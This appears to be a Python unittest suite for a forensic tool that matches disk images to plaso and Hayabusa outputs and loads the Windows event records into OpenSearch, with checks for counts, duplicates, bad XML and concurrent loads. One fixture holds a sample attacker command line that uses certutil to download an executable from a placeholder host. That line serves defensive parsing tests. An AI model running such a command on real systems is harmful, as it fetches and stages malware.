"""python -m unittest discover -s tests   (set RIR_REAL to a folder to also test real output)"""
import gzip, json, os, shutil, sqlite3, sys, tempfile, unittest
from contextlib import redirect_stdout
from io import StringIO
from pathlib import Path
from unittest import mock

sys.path[:0] = [str(Path(__file__).parent), str(Path(__file__).parent.parent)]
import existing, hostmap, ingest
from opensearchpy import OpenSearch
from stub import Stub

T0 = 1_600_000_000_000_000


def evtx(record, us=T0, eid=4624, channel="Security", data="", desc="Creation Time", **extra):
    xml = (f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="P"/>'
           f"<EventID>{eid}</EventID><EventRecordID>{record}</EventRecordID><Channel>{channel}</Channel></System>"
           f"<EventData>{data}</EventData></Event>")
    return {"data_type": "windows:evtx:record", "timestamp": us, "timestamp_desc": desc, "event_identifier": eid,
            "record_number": record, "hostname": "DC01", "message": "m", "parser": "winevtx",
            "display_name": "NTFS:\\Windows\\x.evtx", "xml_string": xml, **extra}


HEAD = "Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details,ExtraFieldInfo,RuleID\n"


class Base(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, self.d)
        self.img, self.out = self.d / "images", self.d / "outputs"
        self.img.mkdir(); self.out.mkdir()
        self.stub = Stub(); self.addCleanup(self.stub.server.shutdown)
        self.client = OpenSearch(self.stub.url)
        self.manifest = self.d / "manifest.json"

    def image(self, name, content=None):
        (self.img / name).write_bytes((content or name).encode())

    def timeline(self, name, events):
        p = self.out / name; p.parent.mkdir(exist_ok=True)
        with gzip.open(p, "wt") as f:
            f.writelines(json.dumps(e) + "\n" for e in events)
        return p

    def storage(self, name, n):
        db = sqlite3.connect(self.out / name)
        db.execute("CREATE TABLE event (x)"); db.executemany("INSERT INTO event VALUES (?)", [(1,)] * n)
        db.commit(); db.close()

    def map(self): return hostmap.build(self.img, self.out)

    def run_it(self, **kw):
        with redirect_stdout(StringIO()):
            self.ok = ingest.run(self.client, "lab", self.map(), self.manifest, **kw)
        return json.loads(self.manifest.read_text())["hosts"]

    def docs(self): return list(self.stub.docs.values())


class HostMap(Base):
    def test_by_file_name_and_folder(self):
        self.image("DC01.E01"); self.image("WEB02.vmdk")
        self.timeline("DC01.E01.jsonl.gz", [evtx(1)])
        (self.out / "WEB02").mkdir(); (self.out / "WEB02/hayabusa.csv").write_text(HEAD)
        m = {i["label"]: [o["kind"] for o in i["outputs"]] for i in self.map()["images"]}
        self.assertEqual(m, {"DC01.E01": ["plaso_timeline"], "WEB02.vmdk": ["hayabusa"]})

    def test_similar_names_stay_apart(self):
        for n in ("DC01.E01", "DC010.E01", "DC01-OLD.E01"): self.image(n)
        for n in ("DC01.jsonl.gz", "DC010.jsonl.gz", "DC01-OLD.jsonl.gz"): self.timeline(n, [evtx(1)])
        for i in self.map()["images"]:
            self.assertEqual(Path(i["outputs"][0]["path"]).name, Path(i["label"]).stem + ".jsonl.gz")

    def test_unmatched_ambiguous_and_duplicate_stop(self):
        self.image("DC01.E01")
        p = self.timeline("mystery.jsonl.gz", [evtx(1)])
        with self.assertRaisesRegex(hostmap.MapError, "mystery"): self.map()
        p.unlink(); self.image("DC01.vmdk"); p = self.timeline("DC01.jsonl.gz", [evtx(1)])
        with self.assertRaisesRegex(hostmap.MapError, "DC01.E01, DC01.vmdk"): self.map()
        p.unlink(); self.image("COPY.E01", "DC01.E01")
        with self.assertRaisesRegex(hostmap.MapError, "Same content"): self.map()

    def test_split_e01_is_one_image(self):
        for n in ("DC01.E01", "DC01.E02", "DC01.E10"): self.image(n)
        images = self.map()["images"]
        self.assertEqual([[f[0] for f in i["files"]] for i in images], [["DC01.E01", "DC01.E02", "DC01.E10"]])

    def test_name_shared_by_two_images_warns(self):
        for n in ("A.E01", "B.E01"):
            self.image(n); self.timeline(n + ".jsonl.gz", [evtx(1)])
        self.assertTrue(any("several images" in w for w in self.map()["warnings"]))


class Ingest(Base):
    def one(self, events, stored=None):
        self.image("DC01.E01"); self.timeline("DC01.jsonl.gz", events)
        self.storage("DC01.plaso", len(events) if stored is None else stored)
        (self.out / "DC01_hayabusa.csv").write_text(HEAD)

    def test_ready_only_when_everything_adds_up(self):
        self.one([evtx(1), evtx(2)]); h = self.run_it()["DC01.E01"]
        self.assertTrue(self.ok); self.assertEqual((h["status"], h["problems"], h["warnings"]), ("ready", [], []))

    def test_plaso_double_record_becomes_one(self):
        self.one([evtx(1), evtx(1, desc="Content Modification Time")]); h = self.run_it()["DC01.E01"]
        self.assertEqual((len(self.docs()), h["plaso"]["repeated"], h["status"]), (1, 1, "ready"))

    def test_fields(self):
        logon = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in dict(
            TargetUserName="admin", SubjectUserName="-", LogonType="10", IpAddress="::ffff:203.0.113.9").items())
        proc = ('<Data Name="NewProcessName">C:\\Windows\\System32\\certutil.exe</Data>'
                '<Data Name="CommandLine">certutil -urlcache -f http://x/a.exe</Data>')
        self.one([evtx(1, data=logon), evtx(2, T0 + 1, 4688, data=proc)]); self.run_it()
        a, b = sorted(self.docs(), key=lambda d: d["ts_us"])
        self.assertEqual((a["user"], a["logon_type"], a["src_ip"], a["record_id"], a["image"]),
                         ("admin", 10, "203.0.113.9", 1, "DC01.E01"))
        self.assertEqual((b["proc_name"], b["proc_cmd"]), ("certutil.exe", "certutil -urlcache -f http://x/a.exe"))

    def test_awkward_xml(self):
        bad = evtx(1); bad["xml_string"] = bad["xml_string"].replace("<EventData>", "<EventData><Data>a\x01b</Data><Data>c</Data>")
        dtd = evtx(2); dtd["xml_string"] = '<!DOCTYPE x [<!ENTITY a "b">]>' + dtd["xml_string"]
        broken = evtx(3); broken["xml_string"] = "<Event><Sys"
        self.one([bad, dtd, broken]); h = self.run_it()["DC01.E01"]
        self.assertEqual(h["plaso"]["xml"], {"cleaned": 1, "refused_dtd": 1, "failed": 1})
        self.assertEqual((h["status"], len(self.docs())), ("ready_with_warnings", 3))
        self.assertTrue(all(d["raw"] for d in self.docs()))

    def test_rerun_adds_nothing(self):
        self.one([evtx(1), evtx(2)]); self.run_it(); h = self.run_it()["DC01.E01"]
        self.assertEqual((len(self.docs()), h["status"]), (2, "ready"))

    def test_leftovers_fail_until_replaced(self):
        self.one([evtx(1), evtx(2)]); self.run_it()
        self.timeline("DC01.jsonl.gz", [evtx(1)]); (self.out / "DC01.plaso").unlink(); self.storage("DC01.plaso", 1)
        self.assertIn("earlier run", self.run_it()["DC01.E01"]["problems"][0])
        self.assertEqual((self.run_it(replace=True)["DC01.E01"]["status"], len(self.docs())), ("ready", 1))

    def test_busy_cluster_is_retried(self):
        self.one([evtx(1), evtx(2)]); self.stub.busy = 1
        self.assertEqual(self.run_it()["DC01.E01"]["status"], "ready")

    def test_failures_are_loud(self):
        self.one([evtx(i, T0 + i) for i in range(200)])
        cases = {
            "rejected 1": lambda: setattr(self.stub, "refuse", lambda d: d.get("record_id") == 7),
            "index holds 199": lambda: (setattr(self.stub, "refuse", None), self.stub.docs.clear(), setattr(self.stub, "lose", 1)),
        }
        for text, act in cases.items():
            with self.subTest(text):
                act(); h = self.run_it()["DC01.E01"]
                self.assertFalse(self.ok); self.assertEqual(h["status"], "failed"); self.assertIn(text, " ".join(h["problems"]))
        gz = self.out / "DC01.jsonl.gz"; whole = gz.read_bytes()
        gz.write_bytes(whole[:len(whole) // 2]); m = self.map_without_names()
        with redirect_stdout(StringIO()): ok = ingest.run(self.client, "lab", m, self.manifest)
        self.assertFalse(ok); self.assertIn("cut short", self.manifest.read_text())

    def map_without_names(self): return hostmap.build(self.img, self.out, scan_names=False)

    def test_short_export_and_wrong_storage(self):
        self.one([evtx(1)], stored=100)
        self.assertIn("99 of 100", " ".join(self.run_it()["DC01.E01"]["problems"]))
        (self.out / "DC01.plaso").unlink(); self.storage("DC01.plaso", 0)
        self.assertIn("don't belong together", " ".join(self.run_it()["DC01.E01"]["problems"]))

    def test_unsorted_and_junk(self):
        self.one([evtx(1, T0 + 5), evtx(2, T0)]); self.assertIn("time order", " ".join(self.run_it()["DC01.E01"]["problems"]))
        with gzip.open(self.out / "DC01.jsonl.gz", "wt") as f: f.write(json.dumps(evtx(1)) + "\n{broken\n")
        h = self.run_it(replace=True)["DC01.E01"]
        self.assertEqual((h["status"], h["plaso"]["invalid"]), ("failed", 1)); self.assertTrue(Path(h["rejects_file"]).exists())

    def test_missing_security_log_and_other_host(self):
        self.one([evtx(1, channel="System")]); self.image("WEB02.E01")
        h = self.run_it(only="DC01.E01")
        self.assertIn("no Security log", " ".join(h["DC01.E01"]["warnings"])); self.assertEqual(h["WEB02.E01"]["status"], "not_ingested")

    def test_crash_never_leaves_host_ready(self):
        self.one([evtx(1)]); self.run_it(); real = ingest.ingest_host
        ingest.ingest_host = lambda *a: (_ for _ in ()).throw(KeyboardInterrupt)
        try:
            with self.assertRaises(KeyboardInterrupt): self.run_it()
        finally: ingest.ingest_host = real
        self.assertEqual(json.loads(self.manifest.read_text())["hosts"]["DC01.E01"]["status"], "ingesting")

    def test_two_loads_at_once(self):
        """The second load starts and finishes while the first is still running. Neither may undo the other."""
        self.one([evtx(1)]); self.image("WEB02.E01"); self.timeline("WEB02.jsonl.gz", [evtx(1)]); m, real = self.map_without_names(), ingest.ingest_host
        load = lambda only: ingest.run(self.client, "lab", m, self.manifest, only)
        begun = []
        def slow(client, index, image, *a):
            begun.append(image["label"])
            if begun == ["DC01.E01"]:
                load("WEB02.E01")
                load("DC01.E01")                                         # the same host twice: must be refused
            return real(client, index, image, *a)
        ingest.ingest_host = slow
        try:
            with redirect_stdout(StringIO()) as said: load("DC01.E01")
        finally: ingest.ingest_host = real
        hosts = json.loads(self.manifest.read_text())["hosts"]
        for h in ("DC01.E01", "WEB02.E01"):
            self.assertTrue(hosts[h]["status"].startswith("ready"), (h, hosts[h]["status"]))
        self.assertEqual(begun, ["DC01.E01", "WEB02.E01"]); self.assertIn("another load of this host", said.getvalue())

    def test_existing_index_beside_a_load(self):
        """An index load keeps what other loads wrote, and leaves a host alone that one of them is working on."""
        records = [{**evtx(i), "hostname": h} for h in ("DC01", "WEB02") for i in (1, 2)]
        class Source:
            def count(self, **_): return {"count": len(records)}
        self.image("DC01.E01"); self.image("WEB02.E01")
        state = self.d / "state"; (state / "lab").mkdir(parents=True); path = state / "lab" / "manifest.json"
        ingest.change(path, "lab", "rir-lab", lambda m: m["hosts"].update({"FS01.E01": {"status": "ready", "image_id": "f"}}))
        ask = lambda: existing.load(self.client, {"case": "lab", "index": "import-lab"})
        hosts = lambda: {k: h["status"] for k, h in json.loads(path.read_text())["hosts"].items()}
        with (mock.patch.dict(os.environ, RIR_STATE=str(state), RIR_CUSTODY=str(self.d), RIR_EVIDENCE=str(self.d / "none")),
              mock.patch.object(existing, "source", lambda: (Source(), False)), mock.patch.object(existing.helpers, "scan", lambda *a, **k: [{"_source": r} for r in records])):
            with ingest.only_loader(path, "WEB02") as mine:
                self.assertTrue(mine)
                with self.assertRaisesRegex(existing.CantUse, "being loaded by another run"): ask()
            self.assertEqual(hosts(), {"FS01.E01": "ready", "DC01": "failed"})                # stopped, and says so
            self.assertEqual(ask()["records"], 4)                                             # its own locks are gone, so it can run again
        self.assertEqual(hosts(), {"FS01.E01": "ready", "DC01": "ready_with_warnings", "WEB02": "ready_with_warnings"})

    def test_hayabusa(self):
        self.one([evtx(1)])
        row = '2020-09-17 12:57:13.239 -05:00,Admin added,high,OLDNAME,Sec,4728,950,TgtGrp: Domain Admins ¦ LID: 0x3e6,,r1\n'
        (self.out / "DC01_hayabusa.csv").write_text(HEAD + row + row)
        h = self.run_it()["DC01.E01"]; d = next(d for d in self.docs() if d["source"] == "hayabusa")
        self.assertEqual((h["hayabusa"]["indexed"], h["hayabusa"]["repeated"]), (1, 1))
        self.assertEqual((d["@timestamp"], d["channel"], d["record_id"], d["image"], d["host_reported"]),
                         ("2020-09-17T17:57:13.239000+00:00", "Security", 950, "DC01.E01", "OLDNAME"))


@unittest.skipUnless(os.environ.get("RIR_REAL"), "RIR_REAL not set")
class Real(Base):
    def test_real_output(self):
        for f in Path(os.environ["RIR_REAL"]).iterdir(): shutil.copy(f, self.out)
        self.image("REAL.E01"); h = self.run_it()["REAL.E01"]
        print(json.dumps({k: v for k, v in h.items() if k != "files"}, indent=1))
        self.assertNotEqual(h["status"], "failed")


if __name__ == "__main__":
    unittest.main()
